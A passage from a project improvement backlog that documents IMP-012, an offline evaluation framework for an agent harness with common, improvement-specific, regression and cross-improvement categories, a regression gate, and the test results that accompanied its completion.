  keys); compatibility + interoperability + regression tests wired into the suite/CI;
  immutability assertions extended to each new framework fixture.
- **Dependencies:** extends the onboarding engine (IMP-005 area) and the analyzer/adapter
  registry. **Scope note:** large, multi-cycle; implement incrementally (likely first:
  Antigravity analyzer + the interop/regression fixture harness), one sub-deliverable to
  full DoD at a time per §8. **Risks/limitations:** code-defined frameworks
  (LangChain/LangGraph) expose behaviour only at runtime — preservation is validated via
  the sandbox conformance hook, which is offline-static by default; deep per-platform
  execution adapters are staged, not all at once.

### IMP-012 — Comprehensive Evaluation (Evals) framework + mandatory protocol gate — **P1** — `done`
> **Added by user request (2027-01-02).** Also codified in PROTOCOL **§10a** (plus
> §8/§14/§15/§16) as a **permanent, mandatory acceptance gate** for every improvement,
> with a dedicated guide [`../EVALS.md`](../EVALS.md).

- **Objective:** a single, versioned, fully-offline evaluation framework that covers all
  existing and future improvements, with four mandatory categories — **Common** (every
  improvement: functionality, security, compatibility, interoperability, performance,
  architectural integrity), **Improvement-Specific** (each improvement's functional
  requirements / security objectives / expected behaviour / effectiveness), **Regression**
  (no existing capability, integration, security control or architectural principle is
  broken/weakened), and **Cross-Improvement** (conflicts, unintended interactions,
  dependencies between improvements). Defining, executing and passing these evals is
  **mandatory before any improvement is complete**; the framework **evolves with the
  system** so coverage stays comprehensive; and **no improvement is accepted if it
  introduces regressions or compromises previously established functionality, security
  controls or architectural principles.**
- **Verify-first (baseline):** a tiny `harness/observability/evals.py` existed (3 red-team
  checks via `default_cases()`/`run_evals()`, surfaced by the CLI + `/api/evals`). Gaps:
  no category taxonomy, no regression/cross-improvement coverage, no per-improvement
  traceability, no acceptance gate, no evolution discipline.
- **Implementation:** converted the module into a package `harness/observability/evals/`
  (`framework.py` + `cases/{common,improvements,regression,cross}.py`). Added
  `EvalCategory` (common/improvement/regression/cross), `EvalDimension` (the six common
  dimensions), richer `EvalCase`/`EvalResult` (backward-compatible), `EvalReport` with
  `ok` + `regression_ok` gates and `covered_improvements()`, and `build_suite`/`run_suite`.
  Preserved the legacy `default_cases()`/`run_evals()` API (CLI/API/old tests unchanged).
  CLI gained `evals [--category ...]` (grouped table + gate verdict); `/api/evals` now
  returns category/dimension/coverage. 29 evals ship, all green, covering
  IMP-002/003/006/007/008/009/010/011.
- **Acceptance criteria:** ✅ four categories defined and populated; ✅ full suite passes
  offline; ✅ `regression_ok` gate implemented + tested (a failing Common/Regression eval
  trips it, a failing Improvement eval does not); ✅ improvement coverage traceable; ✅
  PROTOCOL makes evals mandatory in DoD (§10a/§15) and the workflow (§14 step 6); ✅
  backward-compatible API retained; ✅ guide documented (`docs/EVALS.md`).
- **Testing/validation:** 10 new offline tests (`tests/test_evals_framework.py`) +
  existing `tests/test_observability.py` still green; full suite 324 passed / 2 skipped;
  ruff + black clean tree-wide.
- **Dependencies:** none new. **Risks/limitations:** the performance-dimension eval uses a
  generous time budget (catches gross regressions, not micro-optimisation); repo-artifact
  evals (e.g. lockfile) skip gracefully when installed outside a checkout.
